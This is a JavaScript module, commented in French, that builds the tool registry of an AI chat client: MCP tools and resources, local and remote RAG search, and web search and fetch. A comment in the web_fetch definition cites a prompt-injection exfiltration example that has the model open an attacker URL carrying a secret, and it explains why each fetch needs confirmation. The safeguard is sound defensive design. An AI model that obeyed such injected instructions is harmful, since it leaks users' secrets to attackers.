// Registre d'outils exposés au modèle :
//   - outils des serveurs MCP configurés (découverte via tools/list, appel via tools/call)
//   - "rag_search" : recherche dans les collections locales actives (IndexedDB)
//   - endpoints RAG HTTP distants (POST JSON configurable)
import { needsRefresh } from "./oauth.js";
import { McpClient } from "./mcp.js";
import { slug, truncate, safeJsonParse, withTimeout, isAbortError } from "./util.js";
import { webSearch, webFetch, formatSearchResults, formatPage } from "./web.js";

const WIRE_MAX = 64; // limite des noms de fonctions (OpenAI / Anthropic)

function normalizeSchema(schema) {
  const s = schema && typeof schema === "object" ? { ...schema } : {};
  delete s.$schema;
  s.type = "object";
  if (!s.properties || typeof s.properties !== "object") s.properties = {};
  return s;
}

const clamp = (n, lo, hi) => Math.min(hi, Math.max(lo, n));

/** Extraits numérotés à partir de offset + 1 (numérotation unique sur tout un tour, pour les citations). */
export function formatRagResults(results, warnings = [], offset = 0) {
  const note = warnings.length ? `\n\n(${warnings.join(" ")})` : "";
  if (!results.length) return "Aucun résultat." + note;
  return (
    results
      .map((r, i) => {
        const where = [`collection : ${r.collectionName}`, r.page ? `p. ${r.page}` : ""].filter(Boolean).join(", ");
        return `[${offset + i + 1}] ${r.docName} (${where})${r.docUrl ? `\n${r.docUrl}` : ""}\n${r.text}`;
      })
      .join("\n\n") + note
  );
}

/** Source affichable d'une citation (extrait plafonné, lien http(s) uniquement). */
export function toSource(r, n, query = "") {
  const url = typeof r.docUrl === "string" && /^https?:\/\//i.test(r.docUrl) ? r.docUrl : null;
  return {
    n,
    ...(r.docId ? { docId: String(r.docId), idx: Number.isInteger(r.idx) ? r.idx : null } : {}), // base locale : « Voir dans le document »
    query: String(query ?? "").slice(0, 300),
    docName: String(r.docName ?? "Source"),
    collectionName: r.collectionName ? String(r.collectionName) : "",
    page: Number.isInteger(r.page) ? r.page : null,
    url,
    text: String(r.text ?? "").slice(0, 1500),
  };
}

const TEXT_FIELDS = ["text", "content", "chunk", "snippet", "document", "page_content", "body"];

function remoteItems(data, name) {
  if (!Array.isArray(data)) return null;
  return data.map((item) => {
    if (typeof item === "string") return { docName: name, text: item };
    const f = item && TEXT_FIELDS.find((k) => typeof item[k] === "string");
    const title = item && ["title", "source", "document_name", "name", "filename"].map((k) => item[k]).find((v) => typeof v === "string" && v);
    const url = item && ["url", "source_url", "link", "uri"].map((k) => item[k]).find((v) => typeof v === "string" && /^https?:\/\//i.test(v));
    return { docName: title || name, title: title || "", text: f ? item[f] : JSON.stringify(item), docUrl: url ?? null, page: Number.isInteger(item?.page) ? item.page : null };
  });
}

function formatRemote(data, name, offset = 0) {
  const items = remoteItems(data, name);
  if (!items) return { text: typeof data === "string" ? data : JSON.stringify(data, null, 2) };
  if (!items.length) return { text: "Aucun résultat." };
  const results = items.map((r) => ({ ...r, collectionName: name }));
  const text = results
    .map((r, i) => `[${offset + i + 1}] ${[r.title, r.page ? `p. ${r.page}` : "", r.docUrl].filter(Boolean).map((x) => x + "\n").join("")}${r.text}`)
    .join("\n\n");
  return { text, results };
}

/** Liste des ressources MCP pour le modèle (une ligne par ressource). */
export function formatResources(list) {
  const items = (list ?? []).filter((r) => r && typeof r.uri === "string");
  if (!items.length) return "Aucune ressource.";
  return items
    .map((r) => `- ${r.uri}${r.name ? ` — ${r.title || r.name}` : ""}${r.mimeType ? ` (${r.mimeType})` : ""}${r.description ? ` : ${String(r.description).slice(0, 200)}` : ""}`)
    .join("\n");
}

export class ToolRegistry {
  /**
   * @param {object} deps
   * @param {() => Promise<{mcpServers:Array, remoteRag:Array, settings:object}>} deps.getConfig
   * @param {() => Promise<Array>} [deps.listCollections]
   * @param {(p:{collectionIds:string[], query:string, topK:number}) => Promise<{results:Array, warnings:string[]}>} [deps.ragSearch]
   * @param {(cfg:object) => McpClient} [deps.clientFactory]
   * @param {typeof fetch} [deps.fetchImpl]
   */
  constructor({ getConfig, listCollections, ragSearch, clientFactory, fetchImpl, refreshOAuth } = {}) {
    this.refreshOAuth = refreshOAuth ?? null; // (server) => server avec jetons renouvelés et enregistrés (feature 028)
    this.getConfig = getConfig;
    this.listCollections = listCollections ?? (async () => []);
    this.ragSearch = ragSearch ?? (async () => ({ results: [], warnings: [] }));
    this.clientFactory = clientFactory ?? ((cfg) => new McpClient(cfg));
    this.fetch = fetchImpl ?? ((...a) => globalThis.fetch(...a));
    this.clients = new Map(); // serverId -> { sig, client, tools, stale, error }
    this.defs = [];
    this.status = [];
    this._byWire = new Map();
    this._queue = Promise.resolve();
  }

  list() {
    return this.defs;
  }

  /** État par source pour l'interface : [{id, type, name, ok, error, toolCount}] */
  getStatus() {
    return this.status;
  }

  /** Redécouvre les outils. Les appels sont sérialisés (pas de clients MCP en double). */
  refresh(opts = {}) {
    const run = this._queue.then(() => this._refresh(opts));
    this._queue = run.catch(() => {});
    return run;
  }

  async _refresh({ signal, force = false, noRetry = false } = {}) {
    const cfg = await this.getConfig();
    const used = new Set();
    const wire = (prefix, name) => {
      const base = `${slug(prefix, 24)}__${slug(name, 36)}`.slice(0, WIRE_MAX - 4);
      let w = base;
      for (let n = 2; used.has(w); n++) w = `${base}_${n}`;
      used.add(w);
      return w;
    };

    const servers = cfg.mcpServers.filter((s) => s.enabled && s.url && !s.blocked); // blocked : stratégie (035)
    for (const [id, e] of [...this.clients]) {
      if (!servers.some((s) => s.id === id)) {
        e.client.close().catch(() => {});
        this.clients.delete(id);
      }
    }

    const perServer = await Promise.all(
      servers.map(async (s0) => {
        let s = s0;
        // OAuth : jeton renouvelé avant expiration (feature 028)
        if (this.refreshOAuth && s.oauth?.refreshToken && needsRefresh(s.oauth)) s = await this.refreshOAuth(s).catch(() => s);
        const sig = JSON.stringify([s.url, s.token, s.headers, s.transport, s.oauth?.accessToken ?? ""]);
        let e = this.clients.get(s.id);
        if (e && e.sig !== sig) {
          e.client.close().catch(() => {});
          this.clients.delete(s.id);
          e = null;
        }
        if (!e) {
          const client = this.clientFactory(s);
          e = { sig, client, tools: null, resources: [], prompts: [], stale: true, error: null };
          client.onToolsChanged = () => {
            e.stale = true;
          };
          this.clients.set(s.id, e);
        }
        if (force || e.stale || e.error) {
          try {
            e.tools = await e.client.listTools({ signal, timeoutMs: 20000 });
            e.error = null;
            e.stale = false;
            // Ressources et prompts : seulement si le serveur les annonce ; une erreur ici ne coupe pas les outils.
            [e.resources, e.prompts] = await Promise.all([
              e.client.listResources?.({ signal, timeoutMs: 20000 }).catch(() => []) ?? [],
              e.client.listPrompts?.({ signal, timeoutMs: 20000 }).catch(() => []) ?? [],
            ]);
          } catch (err) {
            e.error = err.message || String(err);
            e.tools = e.tools ?? [];
            e.needsAuth = err?.status === 401;
            e.wwwAuthenticate = err?.wwwAuthenticate ?? "";
            // Jeton refusé alors qu'un renouvellement est possible : un essai
            if (e.needsAuth && this.refreshOAuth && s.oauth?.refreshToken && !noRetry) {
              const s2 = await this.refreshOAuth({ ...s, oauth: { ...s.oauth, expiresAt: 0 } }).catch(() => null);
              if (s2?.oauth?.accessToken && s2.oauth.accessToken !== s.oauth.accessToken) {
                e.client.close().catch(() => {});
                this.clients.delete(s.id);
                return { s: s2, e: null, retry: true };
              }
            }
            if (e.needsAuth) e.error = s.oauth?.accessToken ? "Connexion OAuth expirée : reconnectez-vous (Paramètres → Outils MCP)." : "Authentification requise : connectez-vous dans Paramètres → Outils MCP (« Se connecter »).";
          }
        }
        return { s, e };
      })
    );
    if (perServer.some((x) => x.retry)) return this._refresh({ signal, force: true, noRetry: true });

    const defs = [];
    const status = [];
    for (const { s, e } of perServer) {
      const name = s.name || s.url;
      for (const t of e.tools ?? []) {
        defs.push({
          wireName: wire(name, t.name),
          name: t.name,
          title: t.title || t.name,
          description: t.description || t.title || "",
          inputSchema: normalizeSchema(t.inputSchema),
          kind: "mcp",
          sourceId: s.id,
          sourceName: name,
          approvalKey: `mcp:${s.id}:${t.name}`,
        });
      }
      const resources = e.error ? [] : (e.resources ?? []).filter((r) => r && typeof r.uri === "string");
      if (resources.length) {
        const sample = resources
          .slice(0, 20)
          .map((r) => `- ${r.uri}${r.name ? ` (${r.name})` : ""}`)
          .join("\n");
        defs.push({
          wireName: wire(name, "resources_list"),
          name: "resources_list",
          title: "Lister les ressources",
          description: `Liste les ressources (documents, fichiers, données) mises à disposition par le serveur MCP « ${name} » : adresse (URI), nom, type, description.`,
          inputSchema: { type: "object", properties: {} },
          kind: "mcp-resources-list",
          sourceId: s.id,
          sourceName: name,
          approvalKey: `mcp:${s.id}:resources/list`,
        });
        defs.push({
          wireName: wire(name, "resource_read"),
          name: "resource_read",
          title: "Lire une ressource",
          description: `Lit le contenu d'une ressource du serveur MCP « ${name} » à partir de son URI. Ressources disponibles (extrait) :\n${sample}${resources.length > 20 ? `\n… et ${resources.length - 20} autre(s) : utilisez resources_list.` : ""}`,
          inputSchema: { type: "object", properties: { uri: { type: "string", description: "URI de la ressource, telle que listée par le serveur." } }, required: ["uri"] },
          kind: "mcp-resource-read",
          sourceId: s.id,
          sourceName: name,
          approvalKey: `mcp:${s.id}:resources/read`,
        });
      }
      status.push({
        id: s.id,
        type: "mcp",
        name,
        ok: !e.error,
        error: e.error,
        needsAuth: !!e.needsAuth,
        toolCount: (e.tools ?? []).length,
        resourceCount: resources.length,
        promptCount: e.error ? 0 : (e.prompts ?? []).length,
      });
    }

    // RAG local
    const collections = await this.listCollections();
    const active = collections.filter((c) => (cfg.settings.ragCollectionIds ?? []).includes(c.id) && c.chunkCount > 0);
    if (active.length) {
      const names = [...new Set(active.map((c) => c.name))];
      used.add("rag_search");
      defs.push({
        wireName: "rag_search",
        name: "rag_search",
        title: "Base de connaissances locale",
        description:
          "Recherche des extraits pertinents dans la base de connaissances locale de l'utilisateur (documents importés). " +
          `Collections disponibles : ${names.join(", ")}.`,
        inputSchema: {
          type: "object",
          properties: {
            query: { type: "string", description: "Requête de recherche en langage naturel." },
            collection: { type: "string", enum: names, description: "Restreindre à une collection (optionnel)." },
            top_k: { type: "integer", minimum: 1, maximum: 20, description: "Nombre d'extraits (défaut : 5)." },
          },
          required: ["query"],
        },
        kind: "rag-local",
        sourceId: "local-rag",
        sourceName: "Base locale",
        approvalKey: "rag:local",
      });
      status.push({ id: "local-rag", type: "rag", name: "Base locale", ok: true, error: null, toolCount: 1 });
    }

    // Recherche web
    if (cfg.settings.webSearchEnabled) {
      used.add("web_search");
      defs.push({
        wireName: "web_search",
        name: "web_search",
        title: "Recherche web",
        description:
          "Recherche sur Internet (titres, URLs et extraits). À utiliser pour les informations récentes ou que tu ne connais pas ; " +
          "cite les URLs des sources dans ta réponse.",
        inputSchema: {
          type: "object",
          properties: {
            query: { type: "string", description: "Requête de recherche (mots-clés)." },
            count: { type: "integer", minimum: 1, maximum: 10, description: "Nombre de résultats (défaut : 5)." },
          },
          required: ["query"],
        },
        kind: "web-search",
        sourceId: "web",
        sourceName: "Web",
        approvalKey: "web:search",
      });
      if (cfg.settings.webFetchEnabled !== false) {
        used.add("web_fetch");
        defs.push({
          wireName: "web_fetch",
          name: "web_fetch",
          title: "Lecture d'une page web",
          description: "Télécharge une page web (http/https) et renvoie son texte. Sert à lire en détail un résultat de recherche.",
          inputSchema: {
            type: "object",
            properties: { url: { type: "string", description: "URL complète de la page." } },
            required: ["url"],
          },
          kind: "web-fetch",
          sourceId: "web",
          sourceName: "Web",
          approvalKey: "web:fetch",
          // Lire une URL choisie par le modèle peut servir à exfiltrer des données (prompt injection : « ouvre
          // https://attaquant/?d=<secret> ») : chaque lecture est confirmée, « toujours autoriser » n'est pas proposé.
          noAlways: true,
        });
      }
      status.push({ id: "web", type: "web", name: "Recherche web", ok: true, error: null, toolCount: cfg.settings.webFetchEnabled !== false ? 2 : 1 });
    }

    // RAG HTTP distant
    for (const r of cfg.remoteRag.filter((x) => x.enabled && x.url && !x.blocked)) {
      defs.push({
        wireName: wire("rag", r.name || "recherche"),
        name: r.name || "recherche",
        title: r.name,
        description: r.description || "Recherche dans une base documentaire externe.",
        inputSchema: {
          type: "object",
          properties: {
            query: { type: "string", description: "Requête de recherche en langage naturel." },
            top_k: { type: "integer", minimum: 1, maximum: 20, description: "Nombre de résultats (défaut : 5)." },
          },
          required: ["query"],
        },
        kind: "rag-http",
        sourceId: r.id,
        sourceName: r.name || r.url,
        approvalKey: `rag:${r.id}`,
      });
      status.push({ id: r.id, type: "rag-http", name: r.name || r.url, ok: true, error: null, toolCount: 1 });
    }

    this.defs = defs;
    this.status = status;
    this._byWire = new Map(defs.map((d) => [d.wireName, d]));
    this._names = new Map(servers.map((x) => [x.id, x.name || x.url]));
    return { tools: defs, status };
  }

  /** Prompts MCP des serveurs connectés (modèles de requêtes proposés à l'utilisateur, jamais au modèle). */
  prompts() {
    const out = [];
    for (const [id, e] of this.clients) {
      if (e.error) continue;
      for (const p of e.prompts ?? []) {
        if (!p || typeof p.name !== "string") continue;
        out.push({
          serverId: id,
          serverName: this._names?.get(id) ?? id,
          name: p.name,
          title: String(p.title || p.name),
          description: String(p.description ?? ""),
          arguments: (Array.isArray(p.arguments) ? p.arguments : [])
            .filter((a) => a && typeof a.name === "string")
            .map((a) => ({ name: a.name, title: String(a.title || a.name), description: String(a.description ?? ""), required: !!a.required })),
        });
      }
    }
    return out;
  }

  /** Texte d'un prompt MCP, arguments remplis, à placer dans la zone de saisie. */
  async getPrompt(serverId, name, args = {}, { signal } = {}) {
    const e = this.clients.get(serverId);
    if (!e) throw new Error("Serveur MCP non connecté.");
    const r = await e.client.getPrompt(name, args, { signal });
    return r.text;
  }

  /** Exécute un outil. Renvoie { text, isError }. Les annulations sont propagées (exception). */
  /**
   * @param {object} opts  sourceOffset : nombre de sources déjà numérotées dans le tour (citations [n])
   * @returns {Promise<{text:string, isError:boolean, sources?:object[]}>}
   */
  async call(wireName, args, { signal, sourceOffset = 0 } = {}) {
    const def = this._byWire.get(wireName);
    if (!def) return { text: `Outil inconnu : ${wireName}`, isError: true };
    const cfg = await this.getConfig();
    const max = cfg.settings.maxToolResultChars ?? 20000;
    try {
      let r;
      if (def.kind === "mcp" || def.kind.startsWith("mcp-")) {
        const e = this.clients.get(def.sourceId);
        if (!e) throw new Error("Serveur MCP non connecté.");
        if (def.kind === "mcp") r = await e.client.callTool(def.name, args, { signal });
        else if (def.kind === "mcp-resources-list") r = { text: formatResources(await e.client.listResources({ signal, timeoutMs: 30000 })) };
        else {
          const uri = String(args?.uri ?? "").trim();
          if (!uri) return { text: 'Paramètre "uri" manquant.', isError: true };
          r = await e.client.readResource(uri, { signal });
          if (!r.text) r.text = "(ressource vide)";
        }
      } else if (def.kind === "web-search") {
        const results = await webSearch(cfg.settings, args?.query, { signal, fetchImpl: this.fetch, count: args?.count });
        r = { text: formatSearchResults(results, String(args?.query ?? "")) };
      } else if (def.kind === "web-fetch") {
        r = { text: formatPage(await webFetch(args?.url, { signal, fetchImpl: this.fetch, maxChars: max })) };
      } else if (def.kind === "rag-local") {
        r = await this._callLocalRag(args, cfg, sourceOffset);
      } else {
        r = await this._callRemoteRag(def, args, cfg, signal, sourceOffset);
      }
      const out = { text: truncate(r.text || "(résultat vide)", max), isError: !!r.isError };
      if (r.results?.length && !r.isError) out.sources = r.results.map((x, i) => toSource(x, sourceOffset + i + 1, args?.query));
      return out;
    } catch (e) {
      if (signal?.aborted || isAbortError(e)) throw e;
      return { text: `Erreur : ${e.message || e}`, isError: true };
    }
  }

  async _callLocalRag(args, cfg, offset = 0) {
    const query = String(args?.query ?? "").trim();
    if (!query) return { text: 'Paramètre "query" manquant.', isError: true };
    const topK = clamp(parseInt(args?.top_k, 10) || cfg.settings.ragTopK || 5, 1, 20);
    let ids = cfg.settings.ragCollectionIds ?? [];
    if (args?.collection) {
      const cols = await this.listCollections();
      ids = cols.filter((c) => ids.includes(c.id) && c.name === args.collection).map((c) => c.id);
      if (!ids.length) return { text: `Collection inconnue : ${args.collection}`, isError: true };
    }
    const { results, warnings } = await this.ragSearch({ collectionIds: ids, query, topK, ...(this.docFilter?.length ? { docIds: this.docFilter } : {}) });
    return { text: formatRagResults(results, warnings, offset), results };
  }

  async _callRemoteRag(def, args, cfg, signal, offset = 0) {
    const src = cfg.remoteRag.find((r) => r.id === def.sourceId);
    if (!src) throw new Error("Source RAG introuvable.");
    const query = String(args?.query ?? "").trim();
    if (!query) return { text: 'Paramètre "query" manquant.', isError: true };
    const topK = clamp(parseInt(args?.top_k, 10) || cfg.settings.ragTopK || 5, 1, 20);
    const q = JSON.stringify(query).slice(1, -1); // échappement JSON de la requête
    const template = src.bodyTemplate || '{"query": "{{query}}", "top_k": {{top_k}}}';
    const body = template.replace(/\{\{(query|top_k)\}\}/g, (_, k) => (k === "query" ? q : String(topK)));
    if (safeJsonParse(body) === undefined) {
      return { text: "Le modèle de corps de requête n'est pas un JSON valide après substitution.", isError: true };
    }
    const headers = { "Content-Type": "application/json", ...(src.headers || {}) };
    const hasAuth = Object.keys(headers).some((k) => k.toLowerCase() === "authorization");
    if (src.token && !hasAuth) headers.Authorization = `Bearer ${src.token}`;

    const t = withTimeout(60000, signal);
    let res;
    let text;
    try {
      res = await this.fetch(src.url, { method: "POST", headers, body, signal: t.signal });
      text = await res.text();
    } finally {
      t.dispose();
    }
    if (!res.ok) return { text: `HTTP ${res.status} : ${text.slice(0, 300)}`, isError: true };
    const j = safeJsonParse(text);
    if (j === undefined) return { text };
    let data = j;
    for (const key of String(src.resultPath || "").split(".").filter(Boolean)) data = data?.[key];
    return formatRemote(data, src.name || "Service RAG", offset);
  }

  async close() {
    await Promise.all([...this.clients.values()].map((e) => e.client.close().catch(() => {})));
    this.clients.clear();
  }
}
